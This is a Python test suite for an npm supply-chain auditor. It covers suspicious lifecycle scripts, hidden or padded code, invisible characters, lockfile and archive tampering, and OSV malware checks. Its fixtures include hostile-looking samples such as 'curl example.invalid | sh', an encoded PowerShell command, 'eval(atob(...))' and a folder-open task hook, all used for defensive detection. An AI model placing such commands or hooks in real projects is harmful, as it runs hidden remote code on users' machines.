#!/usr/bin/env python3
"""Hermetic tests, including when run before submodule checkout and npm install."""
import base64
import contextlib
import hashlib
import importlib.util
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest
from unittest.mock import patch

sys.dont_write_bytecode = True
spec = importlib.util.spec_from_file_location('audit_npm', Path(__file__).with_name('audit_npm.py'))
audit = importlib.util.module_from_spec(spec)
spec.loader.exec_module(audit)
SRI = 'sha512-' + base64.b64encode(bytes(64)).decode()


class Indicators(unittest.TestCase):
    def inspect(self, path, data):
        findings = []
        audit.inspect_file(path, data, findings, [], {'untrusted', 'sample@1.0.0'}, required=True)
        return [item[1] for item in findings]

    def test_commands(self):
        for cmd in ('node init', 'node ./init.js', r'node ".\init.cjs"', 'node --no-warnings init',
                    'echo ready && node.exe init.mjs && echo done', 'curl example.invalid | sh',
                    'pwsh -EncodedCommand data'):
            with self.subTest(cmd=cmd):
                data = json.dumps({'scripts': {'build': cmd}}).encode()
                self.assertIn('suspicious npm command', self.inspect('package.json', data))
        escaped = br'{"scripts":{"prepare":"n\u006fde\u0020init"}}'
        self.assertIn('suspicious npm command', self.inspect('package.json', escaped))
        for cmd in ('node initialize.js', 'node scripts/init-project.js', 'npm init', 'node -v'):
            self.assertFalse(self.inspect('package.json', json.dumps({'scripts': {'install': cmd}}).encode()))

    def test_aliases_and_exact_versions(self):
        for name, value in (('untrusted', '^4.0.0'), ('substitute', 'npm:untrusted@latest'), ('alias', 'npm:untrusted'),
                            ('sample', '1.0.0'), ('substitute', 'npm:sample@1.0.0')):
            self.assertIn('agent-security dependency', self.inspect(
                'package.json', json.dumps({'optionalDependencies': {name: value}}).encode()))
        self.assertFalse(self.inspect('package.json', b'{"dependencies":{"sample":"1.0.1"}}'))

    def test_manifest_ambiguity(self):
        for data in (b'{', b'{"scripts":{},"scripts":{}}', b'{"scripts":{"test":null}}'):
            with self.assertRaises(ValueError):
                self.inspect('package.json', data)

    def test_hidden_code(self):
        self.assertFalse(self.inspect('foo.config.js', b'x' * 1000))
        self.assertIn('config line over 1000 bytes', self.inspect('site/tailwind.config.cjs', b'x' * 1001))
        self.assertIn('padded code', self.inspect('postcss.config.js', b'export {}' + b' ' * 7000 + b'x'))
        self.assertIn('padded code', self.inspect('a.ts', b' \t' * 101 + b'x'))
        self.assertFalse(self.inspect('parser.js', b'\1' + b'\t' * 500 + b'\2'))
        self.assertTrue(self.inspect('dist/main.js', b'eval(atob(value))'))
        self.assertTrue(self.inspect('dist/main.js', b'while (!![])'))
        self.assertTrue(self.inspect('dist/main.js', b'global.i = "42-123"'))
        self.assertTrue(self.inspect('nested/setup_bun.js', b''))
        self.assertTrue(self.inspect('nested/.vscode/tasks.json', b'{"runOn":"folderOpen"}'))

    def test_unicode(self):
        for flag in audit.FLAGS:
            self.assertFalse(self.inspect('test.ts', flag))
            self.assertIn('invisible characters', self.inspect('test.ts', flag + '\u200b'.encode() * 6))
        self.assertIn('invisible characters', self.inspect('test.ts', '\U000E0061'.encode() * 6))


class Lockfiles(unittest.TestCase):
    def test_bun_resolution_and_trusted_hooks(self):
        root = {'name': 'app', 'dependencies': {'test': '1.2.3'}}
        manifest = {**root, 'trustedDependencies': ['protobufjs', 'tiny-secp256k1']}
        lock = {'lockfileVersion': 1, 'workspaces': {'': root}, 'trustedDependencies': manifest['trustedDependencies'],
                'packages': {'test': ['test@1.2.3', '', {}, SRI]}}
        def parse():
            data = json.dumps(lock)[:-1] + ',}'
            return list(audit.parse_lock('bun.lock', data.encode(), manifest, {}, None))
        self.assertEqual(parse(), [('test@1.2.3', SRI)])
        lock['packages']['test'][1] = 'https://example.invalid/x'
        with self.assertRaises(ValueError):
            parse()
        lock['packages']['test'] = ['test@file:../elsewhere', {}]
        with self.assertRaises(ValueError):
            parse()
        lock['trustedDependencies'] = ['other']
        with self.assertRaisesRegex(ValueError, 'trustedDependencies'):
            parse()

    def test_npm_alias_and_registry(self):
        row = {'name': '@scope/actual', 'version': '2.0.1', 'integrity': SRI,
               'resolved': 'https://registry.npmjs.org/@scope/actual/-/actual-2.0.1.tgz'}
        lock = {'lockfileVersion': 3, 'packages': {'': {}, 'node_modules/alias': row}}
        def parse():
            return list(audit.parse_lock('package-lock.json', json.dumps(lock).encode(), {}, {}, None))
        self.assertEqual(parse(), [('@scope/actual@2.0.1', SRI)])
        row['resolved'] = 'https://example.invalid/p.tgz'
        with self.assertRaisesRegex(ValueError, 'resolution'):
            parse()
        lock['packages']['']['dependencies'] = {'extra': '1.0.0'}
        with self.assertRaisesRegex(ValueError, 'manifest/lock'):
            parse()

    def test_yarn_alias_and_git_pin(self):
        protocol = 'a' * 40
        url = 'https://github.com/keepkey/device-protocol.git#' + protocol
        data = ('# yarn lockfile v1\n\n"alias@npm:actual@^1":\n  version "1.0.0"\n'
                '  resolved "https://registry.yarnpkg.com/actual/-/actual-1.0.0.tgz#'
                + 'b' * 40 + '"\n  integrity ' + SRI + '\n\n"@keepkey/device-protocol@'
                + url + '":\n  version "1.0.0"\n  resolved "' + url + '"\n')
        self.assertEqual(list(audit.parse_yarn(data, protocol)), [('actual@1.0.0', SRI)])
        for changed in (data.replace(protocol, 'c' * 40), data.replace('actual-1.0.0', 'actual-2.0.0')):
            with self.assertRaises(ValueError):
                list(audit.parse_yarn(changed, protocol))

    def test_pinned_cli_has_no_lifecycle_scripts(self):
        cli = audit.ROOT / 'scripts/protobufjs-cli'
        manifest = json.loads((cli / 'package.json').read_bytes())
        lock = (cli / 'package-lock.json').read_bytes()
        self.assertFalse(manifest.get('scripts'))
        self.assertFalse(any(p.get('hasInstallScript') for p in json.loads(lock)['packages'].values()))
        self.assertGreater(len(list(audit.parse_lock('package-lock.json', lock, manifest, {}, None))), 0)
        self.assertIn('scripts/protobufjs-cli/package-lock.json', audit.LOCKS)


class Archives(unittest.TestCase):
    def pack(self, items):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode='w:gz') as archive:
            for path, data in items:
                info = tarfile.TarInfo(path)
                if data is None:
                    info.type = tarfile.SYMTYPE
                    info.linkname = '/tmp/untrusted'
                    archive.addfile(info)
                else:
                    info.size = len(data)
                    archive.addfile(info, io.BytesIO(data))
        data = buf.getvalue()
        sri = 'sha512-' + base64.b64encode(hashlib.sha512(data).digest()).decode()
        return sri, data

    def test_no_execution_or_extraction(self):
        manifest = b'{"name":"p","version":"1.0.0","scripts":{"install":"node init"}}'
        sri, data = self.pack([('package/package.json', manifest), ('package/./dist/file.js', b'')])
        with patch.object(subprocess, 'Popen', side_effect=AssertionError), \
                patch.object(tarfile.TarFile, 'extract', side_effect=AssertionError), \
                patch.object(tarfile.TarFile, 'extractall', side_effect=AssertionError):
            findings, hooks = audit.inspect_archive('p@1.0.0', sri, data, set())
        self.assertEqual(findings[0][1], 'suspicious npm command')
        self.assertEqual(hooks[0][2], audit.sha256(b'node init'))
        with self.assertRaisesRegex(ValueError, 'integrity'):
            audit.inspect_archive('p@1.0.0', sri, data + b'changed', set())
        with self.assertRaisesRegex(ValueError, 'identity'):
            audit.inspect_archive('p@2.0.0', sri, data, set())

    def test_unsafe_or_ambiguous_archives(self):
        manifest = ('package/package.json', b'{"name":"p","version":"1.0.0"}')
        for items in ([('package/other.js', b'')], [manifest, manifest], [manifest, ('package/file', None)],
                      [manifest, ('package/../../foo', b'')], [manifest, ('/abs/file', b'')]):
            with self.assertRaises(ValueError):
                audit.inspect_archive('p@1.0.0', *self.pack(items), set())

    def test_registry_failure_stops_queued_downloads(self):
        report = {'findings': [], 'hooks': [], 'archivesChecked': 0}
        pins = {f'example{i}@1.0.0': SRI for i in range(200)}
        with patch.object(audit, 'request', side_effect=OSError('registry down')) as fetch:
            with self.assertRaisesRegex(ValueError, 'registry down'):
                audit.scan_archives(pins, report, set())
        self.assertLessEqual(fetch.call_count, 64)
        self.assertEqual(report['archivesChecked'], 0)

    def test_no_redirect_or_bad_http(self):
        with patch.object(audit.http.client, 'HTTPSConnection') as connection:
            response = connection.return_value.getresponse.return_value
            response.status = 302
            with self.assertRaisesRegex(ValueError, '302'):
                audit.request('registry.npmjs.org', '/a', 16)
            response.status = 200
            response.read.return_value = b'x' * 17
            with self.assertRaises(ValueError):
                audit.request('registry.npmjs.org', '/a', 16)


class OSV(unittest.TestCase):
    def setUp(self):
        self.report = {'osvChecked': 0, 'findings': [], 'otherAdvisories': {}}
        self.control = {'vulns': [{'id': audit.OSV_CONTROL_ID}]}

    def test_batch_pagination_and_control(self):
        def reply(host, path, limit, body):
            self.assertEqual((host, path), ('api.osv.dev', '/v1/querybatch'))
            queries = json.loads(body)['queries']
            self.assertLessEqual(len(queries), 250)
            results = []
            for query in queries:
                self.assertEqual(query['package']['ecosystem'], 'npm')
                name = query['package']['name']
                if name == 'axios':
                    self.assertEqual(query['version'], '1.14.1')
                    results.append(self.control)
                elif name == '@test/package' and 'page_token' not in query:
                    results.append({'vulns': [{'id': 'GHSA-test'}], 'next_page_token': 'next'})
                elif name == '@test/package':
                    self.assertEqual(query['page_token'], 'next')
                    results.append({'vulns': [{'id': 'MAL-2026-12345'}]})
                else:
                    results.append({})
            return json.dumps({'results': results}).encode()
        ids = {'@test/package@2.0.0'} | {f'library{i}@1.0.0' for i in range(250)}
        with patch.object(audit, 'request', side_effect=reply):
            audit.query_osv(ids, self.report)
        self.assertEqual(self.report['osvChecked'], len(ids))
        self.assertEqual(self.report['osvControl'], audit.OSV_CONTROL_ID)
        self.assertEqual(self.report['findings'], [['@test/package@2.0.0', 'OSV malware', 'MAL-2026-12345']])
        self.assertEqual(self.report['otherAdvisories'], {'@test/package@2.0.0': ['GHSA-test']})

    def test_bad_responses_cannot_clear(self):
        for result in ([], [{}, {}], [self.control, {'error': 'unknown'}], [self.control, {'vulns': 0}],
                       [self.control, {'next_page_token': []}]):
            with patch.object(audit, 'request', return_value=json.dumps({'results': result}).encode()):
                with self.assertRaises(ValueError):
                    audit.query_osv({'pkg@1.0.0'}, self.report)

    def test_repeated_page_token(self):
        page = {'next_page_token': 'duplicate'}
        with patch.object(audit, 'request', side_effect=[
                json.dumps({'results': [self.control, page]}).encode(),
                json.dumps({'results': [page]}).encode()]):
            with self.assertRaisesRegex(ValueError, 'pagination'):
                audit.query_osv({'pkg@1.0.0'}, self.report)


class Repository(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name).resolve()
        self.report = {'trees': {}, 'hooks': [], 'findings': [], 'branchFiles': 0}

    def test_runtime_enforces_vault_lock(self):
        tree = self.root / 'node_modules'
        simple = tree / '@scope' / 'one'
        nested = simple / 'node_modules' / 'two'
        nested.mkdir(parents=True)
        (simple / 'package.json').write_text('{"name":"@scope/one","version":"1.0.0"}')
        (nested / 'package.json').write_text('{"name":"two","version":"2.0.0"}')
        keys = audit.scan_tree(self.root, tree, self.report, set(), {'@scope/one@1.0.0'})
        self.assertEqual(keys, {'@scope/one@1.0.0', 'two@2.0.0'})
        self.assertEqual(self.report['findings'][0][1:], ['outside Vault lock', 'two@2.0.0'])
        (nested / 'package.json').unlink()
        with self.assertRaisesRegex(ValueError, 'missing package'):
            audit.scan_tree(self.root, tree, self.report, set(), keys)

    @unittest.skipIf(os.name == 'nt', 'symlinks require Developer Mode on Windows')
    def test_links_are_rejected(self):
        tree = self.root / 'node_modules'
        tree.mkdir()
        (tree / 'package').symlink_to(self.root, target_is_directory=True)
        with self.assertRaisesRegex(ValueError, 'unexpected package link'):
            audit.scan_tree(self.root, tree, self.report, set(), set())
        (self.root / 'external').symlink_to(tree, target_is_directory=True)
        (tree / 'a').write_text('test')
        with self.assertRaisesRegex(ValueError, 'unexpected path'):
            audit.source_bytes(self.root, self.root / 'external/a')

    def test_non_default_branch_and_remote_without_checkout(self):
        def git(*args):
            return audit.git(self.root, '-c', 'user.name=Fixture', '-c', 'user.email=test@example.invalid',
                             '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', *args)
        git('init', '-q', '-b', 'main')
        source = self.root / 'package.json'
        source.write_text('{"scripts":{"prepare":"node init"}}')
        git('add', 'package.json')
        git('commit', '-qm', 'old')
        git('update-ref', 'refs/remotes/origin/old', 'HEAD')
        git('branch', 'old')
        source.write_text('{}')
        git('commit', '-qam', 'clean')
        self.report['commit'] = git('rev-parse', 'HEAD').decode().strip()
        audit.scan_branches(self.root, self.report, set())
        self.assertEqual(self.report['branches']['refs'], 3)
        self.assertEqual(self.report['branchFiles'], 2)
        self.assertEqual(len(self.report['findings']), 1)
        self.assertIn('old:/package.json', self.report['findings'][0][0])
        self.assertEqual(source.read_text(), '{}')
        self.assertEqual(git('branch', '--show-current'), b'main\n')

    def test_live_branch_inventory_requires_both_remotes(self):
        commit = 'a' * 40
        heads = (commit + '\trefs/heads/main\n').encode()
        with patch.object(subprocess, 'check_output', side_effect=[heads, heads]):
            audit.verify_heads({commit}, self.report)
        self.assertEqual(set(self.report['remoteHeads']), {'keepkey', 'BitHighlander'})
        for bad in (b'', b'no-ref', b'b' * 40 + b'\trefs/heads/stale\n'):
            with patch.object(subprocess, 'check_output', side_effect=[heads, bad]):
                with self.assertRaises(ValueError):
                    audit.verify_heads({commit}, self.report)

    def test_exit_codes_and_offline_report_isolation(self):
        def run(args, fn, code, expected, filename='source'):
            with patch.object(audit, 'ROOT', self.root), patch.object(audit, 'audit', side_effect=fn), \
                    patch.object(sys, 'argv', ['audit_npm.py'] + args), \
                    contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(audit.main(), code)
            report = self.root / 'artifacts/npm-audit' / (filename + '.json')
            self.assertEqual(json.loads(report.read_bytes())['status'], expected)
            return report
        ok = lambda *_: None
        run([], ok, 0, 'PASS')
        report = run([], OSError('network unavailable'), 2, 'INCOMPLETE')
        run(['--offline'], ok, 0, 'OFFLINE', 'source-offline')
        self.assertEqual(json.loads(report.read_bytes())['status'], 'INCOMPLETE')
        run([], lambda r, o, result: result['findings'].append(['test', 'malware']), 1, 'BLOCKED')

    def test_release_report_requires_all_live_checks(self):
        def run(args, **changes):
            def fixture(_root, _options, report):
                report.update(locked=['p@1.0.0'], bootstrap=['yarn@1.22.22'], branchFiles=1,
                              remoteHeads={'keepkey': {}, 'BitHighlander': {}},
                              archivesChecked=2, osvChecked=2, osvControl=audit.OSV_CONTROL_ID)
                report.update(changes)
            with patch.object(audit, 'ROOT', self.root), patch.object(audit, 'audit', side_effect=fixture), \
                    patch.object(sys, 'argv', ['audit_npm.py', '--report', 'release', *args]), \
                    contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                code = audit.main()
            status = json.loads((self.root / 'artifacts/npm-audit/release.json').read_bytes())['status']
            return code, status
        full = ['--branches', '--archives']
        self.assertEqual(run(full), (0, 'PASS'))
        for args in ([], ['--branches'], ['--archives']):
            self.assertEqual(run(args), (2, 'INCOMPLETE'))
        for change in ({'archivesChecked': 1}, {'osvChecked': 1}, {'osvControl': ''},
                       {'branchFiles': 0}, {'remoteHeads': {'keepkey': {}}}):
            self.assertEqual(run(full, **change), (2, 'INCOMPLETE'))


class ReleaseIntegration(unittest.TestCase):
    @unittest.skipUnless(shutil.which('make') and os.name == 'posix', 'requires POSIX make')
    def test_parallel_release_cannot_install_after_a_failed_audit(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / audit.VAULT).mkdir(parents=True)
            (root / audit.VAULT / 'package.json').write_text('{"version": "0.0.0"}')
            (root / 'Makefile').write_bytes((audit.ROOT / 'Makefile').read_bytes())
            # No signing tools, credentials, dependency managers or remote repos.
            (root / 'fail.sh').write_text('echo "rejected $*"\nexit 1\n')
            for target in ('build-stable', 'build-canary', 'build-signed', 'preflight',
                           'sign-release', 'sign-release-intel'):
                with self.subTest(target=target):
                    run = subprocess.run(
                        ['make', '-j4', '-o', 'submodules', '-o', 'test-audit-npm', '-o', 'notary-check',
                         '-o', 'release-devkit-guard', 'NPM_AUDIT=sh fail.sh', 'MAKE=echo UNEXPECTED', target],
                        cwd=root, capture_output=True, text=True, env={'PATH': os.environ['PATH']}, timeout=10)
                    self.assertNotEqual(run.returncode, 0)
                    self.assertIn('rejected --branches --archives --report release', run.stdout, run.stderr)
                    self.assertNotIn('UNEXPECTED', run.stdout)
                    self.assertNotIn('bun run', run.stdout)

    def test_windows_and_native_signing_order(self):
        windows = (audit.ROOT / 'scripts/build-windows-production.ps1').read_text()
        self.assertLess(windows.index('--archives --branches --report release'), windows.index('hutch run install'))
        self.assertLess(windows.index('--installed --report installed'), windows.index('    bun run build'))
        self.assertLess(windows.index('--staged --bundle $AppNodeModulesDir'), windows.index('foreach ($file in $filesToSign)'))
        project = audit.ROOT / audit.VAULT
        commands = json.loads((project / 'package.json').read_bytes())['scripts']
        for channel in ('stable', 'canary'):
            command = commands['build:' + channel]
            self.assertLess(command.index('--installed'), command.index('bundle-backend.ts'))
            self.assertLess(command.index('collect-externals.ts --release'), command.index('build-signed.ts'))
        collection = (project / 'scripts/collect-externals.ts').read_text()
        self.assertLess(collection.index("'--staged'"), collection.index("'codesign'"))


if __name__ == '__main__':
    unittest.main()
